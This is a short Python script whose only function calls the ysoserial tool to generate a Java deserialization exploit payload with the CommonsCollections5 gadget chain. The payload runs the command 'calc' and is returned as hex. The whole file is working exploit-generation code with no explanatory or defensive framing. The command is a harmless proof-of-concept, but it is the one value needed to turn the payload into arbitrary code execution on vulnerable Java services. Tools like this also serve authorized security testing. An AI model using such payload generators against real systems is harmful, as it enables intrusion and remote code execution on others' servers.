import subprocess

def generate():
    gadget = "CommonsCollections5"
    payload = subprocess.check_output(["ysoserial", gadget, "calc"])
    return payload.hex()
